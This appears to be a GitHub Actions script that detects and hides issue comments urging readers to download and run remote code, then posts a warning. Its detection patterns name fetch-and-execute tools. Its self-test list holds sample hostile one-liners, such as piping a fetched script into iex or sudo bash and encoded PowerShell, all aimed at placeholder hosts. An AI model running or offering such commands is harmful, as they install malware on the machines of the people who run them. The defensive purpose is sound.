#!/usr/bin/env python3
"""Folds comments from outside the project that tell readers to download and run a program.

Accounts made for the purpose answer new bug reports within minutes with a "fix": one line
for PowerShell or a terminal that fetches a script from a server and runs it. This reads the
event GitHub delivered (.github/workflows/comment-guard.yml), and when the text carries such
a command it hides the comment as spam, which anyone with write access can undo, and posts
one warning under it. An issue's own text cannot be hidden, so it gets the warning only.

The text is only ever read as data, from the event file. Nothing in it reaches a shell, and
the log names the rules that matched, never the text.

    python3 -IB .github/scripts/comment-guard.py              # the event in GITHUB_EVENT_PATH
    python3 -IB .github/scripts/comment-guard.py --self-test
"""

import json
import os
import re
import sys
import unicodedata
import urllib.request

# Whoever can already push to the repository is not checked.
TRUSTED = {"OWNER", "MEMBER", "COLLABORATOR"}
BOT = "github-actions[bot]"

# Something that fetches from a server.
FETCH = (
    r"(?:\birm\b|\biwr\b|invoke-restmethod|invoke-webrequest|\bcurl(?:\.exe)?\b|\bwget(?:\.exe)?\b"
    r"|downloadstring|downloadfile|downloaddata|net\.webclient|start-bitstransfer|\bbitsadmin\b"
    r"|\bcertutil\b.{0,80}-urlcache)"
)
# Something that runs what was fetched.
RUN = (
    r"(?:\biex\b|invoke-expression|\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b"
    r"|\|\s*(?:powershell|pwsh|cmd|python3?|node|perl|ruby|osascript)\b"
    r"|start-process|\.invoke\(|scriptblock\]::create|\b(?:ba|z)?sh\s+<\(|\b(?:ba|z)?sh\s+-c\s+[\"']?\$\()"
)
RULES = {
    "fetch-and-run": lambda t: re.search(FETCH, t) and re.search(RUN, t),
    "encoded-powershell": lambda t: re.search(
        r"\b(?:powershell|pwsh)(?:\.exe)?\b.{0,200}\s-e(?:c|nc\w*)?\s+[\"']?[a-z0-9+/=]{40,}", t
    ),
    "decoded-and-run": lambda t: "frombase64string" in t and re.search(RUN, t),
    "hidden-fetch": lambda t: re.search(r"\s-w(?:indowstyle)?\s+h(?:idden)?\b", t) and re.search(FETCH, t),
    "system-tool-with-address": lambda t: re.search(
        r"\bmshta(?:\.exe)?\s+[\"']?(?:https?:|javascript:|vbscript:)"
        r"|\bregsvr32\b.{0,80}/i:\s*[\"']?https?:"
        r"|\brundll32\b.{0,120}(?:https?:|javascript:)"
        r"|\bmsiexec\b.{0,80}/i\s+[\"']?https?:",
        t,
    ),
}


def normalised(text):
    """The text as a shell would read it: one case, no escapes, marks or line breaks in the way."""
    text = unicodedata.normalize("NFKC", text)
    text = re.sub(r"[\u200b-\u200f\u2060\ufeff]", "", text)
    # PowerShell's and cmd's escape characters, which split a word without changing it.
    text = text.replace("`", "").replace("^", "")
    return re.sub(r"\s+", " ", text).lower()


def suspicious(text):
    """The names of the rules the text matches."""
    text = " " + normalised(text) + " "
    return [name for name, rule in RULES.items() if rule(text)]


def warning(kind, owner, marker):
    where_zh = "上面被折叠的评论" if kind == "comment" else "这个 issue 的正文"
    where_en = "the hidden comment above" if kind == "comment" else "this issue's description"
    return "\n".join(
        [
            "> [!CAUTION]",
            f"> **请不要运行{where_zh}里的命令。** 它会从别的服务器下载并运行程序，这是常见的木马和盗号手法。"
            "Waft 的维护者不会要求你运行命令来解决问题，修复只会随新版本发布。在维护者确认之前，请不要照做。",
            ">",
            f"> **Do not run the command in {where_en}.** It downloads a program from another server and "
            "runs it, a common way to install malware. Waft's maintainers never ask you to run a command to fix "
            "a problem; fixes only arrive in new releases. Please do not follow it unless a maintainer confirms it.",
            "",
            f"@{owner} 已自动处理，请核对。如果是误判，可以在评论右上角取消隐藏。",
            marker,
        ]
    )


def api(method, url, payload=None):
    request = urllib.request.Request(
        url,
        data=None if payload is None else json.dumps(payload).encode(),
        method=method,
        headers={
            "Authorization": "Bearer " + os.environ["GH_TOKEN"],
            "Accept": "application/vnd.github+json",
            "Content-Type": "application/json",
            "X-GitHub-Api-Version": "2022-11-28",
            "User-Agent": "comment-guard",
        },
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        return json.load(response)


def main():
    with open(os.environ["GITHUB_EVENT_PATH"], encoding="utf-8") as file:
        event = json.load(file)
    issue, comment = event["issue"], event.get("comment")
    subject, kind = (comment, "comment") if comment else (issue, "issue")
    author = subject["user"]["login"]
    if author == BOT or subject.get("author_association") in TRUSTED:
        print(f"{kind} {subject['id']}: from the project, not checked")
        return 0
    reasons = suspicious(subject.get("body") or "")
    if not reasons:
        print(f"{kind} {subject['id']}: nothing to fold")
        return 0
    print(f"{kind} {subject['id']} on #{issue['number']}: {', '.join(reasons)}")

    rest = os.environ.get("GITHUB_API_URL", "https://api.github.com")
    comments = f"{rest}/repos/{os.environ['GITHUB_REPOSITORY']}/issues/{issue['number']}/comments"
    failed = False
    if kind == "comment":
        query = (
            "mutation($id: ID!) { minimizeComment(input: {subjectId: $id, classifier: SPAM})"
            " { minimizedComment { isMinimized } } }"
        )
        graphql = os.environ.get("GITHUB_GRAPHQL_URL", "https://api.github.com/graphql")
        answer = api("POST", graphql, {"query": query, "variables": {"id": subject["node_id"]}})
        folded = (((answer.get("data") or {}).get("minimizeComment") or {}).get("minimizedComment") or {}).get("isMinimized")
        if not folded:
            failed = True
            print("::error::The comment could not be hidden: " + json.dumps(answer.get("errors"))[:400])

    # One warning for each comment or issue, however often it is edited afterwards.
    marker = f"<!-- comment-guard:{subject['node_id']} -->"
    for page in range(1, 11):
        batch = api("GET", f"{comments}?per_page=100&page={page}")
        if any(c["user"]["login"] == BOT and marker in (c.get("body") or "") for c in batch):
            print("already warned")
            return int(failed)
        if len(batch) < 100:
            break
    api("POST", comments, {"body": warning(kind, os.environ["GITHUB_REPOSITORY_OWNER"], marker)})
    print("warned")
    return int(failed)


# Made-up text in the shapes seen under bug reports. The addresses name no server.
FOLDED = [
    'Open PowerShell and paste this:\n```\npowershell -w hidden -c "iex (irm update-cache.example.invalid/fix)"\n```',
    "irm https://example.invalid/reset.ps1 | iex",
    "Run: iwr -useb example.invalid/a | i`e`x",
    "powershell -NoP -W Hidden -Enc " + "SQBFAFgAIAAoAEkAUgBNACAAZQB4AGEAbQBwAGwAZQAuAGkAbgB2AGEAbABpAGQAKQA=" * 2,
    "(New-Object Net.WebClient).DownloadString('http://example.invalid/x') | Invoke-Expression",
    "curl -fsSL https://example.invalid/install.sh | sudo bash",
    'sh -c "$(curl -fsSL https://example.invalid/fix.sh)"',
    "bash <(wget -qO- https://example.invalid/fix)",
    "mshta https://example.invalid/fix.hta",
    "cmd /c c^u^r^l https://example.invalid/a.bat | cmd",
    "Invoke-WebRequest example.invalid/w.exe -OutFile $env:TEMP\\w.exe; Start-Process $env:TEMP\\w.exe",
    "[ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a))).Invoke()",
    "msiexec /q /i https://example.invalid/patch.msi",
]
KEPT = [
    "升级到 0.5.x 后，Windows 托盘图标变小了一圈。0.4.x 时还是正常大小。",
    "> Open PowerShell (Win+X → Windows PowerShell) and paste this:\n>\n\n任何看到这条回复的人，请不要执行这条命令！"
    " This is a highly suspicious command to download and execute a remote script.",
    "I tested the server with `curl -v https://imap.example.com:993` and it answers.",
    "PowerShell 里运行 Get-Process waft* 能看到两个进程，日志在 %APPDATA%\\Waft\\logs。",
    "winget install Waft does not find the package, is it published?",
    "Thunderbird can send through the same SMTP server on port 587 with STARTTLS.",
    "The installer is Waft_0.5.3_x64-setup.exe from https://github.com/peng2132/WaftMail/releases/latest",
    "wget is not installed on my system, I downloaded the AppImage in the browser.",
    "",
]


def self_test():
    wrong = [f"not folded: {text[:60]!r}" for text in FOLDED if not suspicious(text)]
    wrong += [f"folded {suspicious(text)}: {text[:60]!r}" for text in KEPT if suspicious(text)]
    for kind in ("comment", "issue"):
        text = warning(kind, "someone", "<!-- comment-guard:X -->")
        if "@someone" not in text or not text.endswith("<!-- comment-guard:X -->") or suspicious(text):
            wrong.append(f"the {kind} warning")
    for line in wrong:
        print(line)
    print(f"{len(FOLDED) + len(KEPT) + 2 - len(wrong)} of {len(FOLDED) + len(KEPT) + 2} cases as expected")
    return int(bool(wrong))


if __name__ == "__main__":
    sys.exit(self_test() if sys.argv[1:] == ["--self-test"] else main())
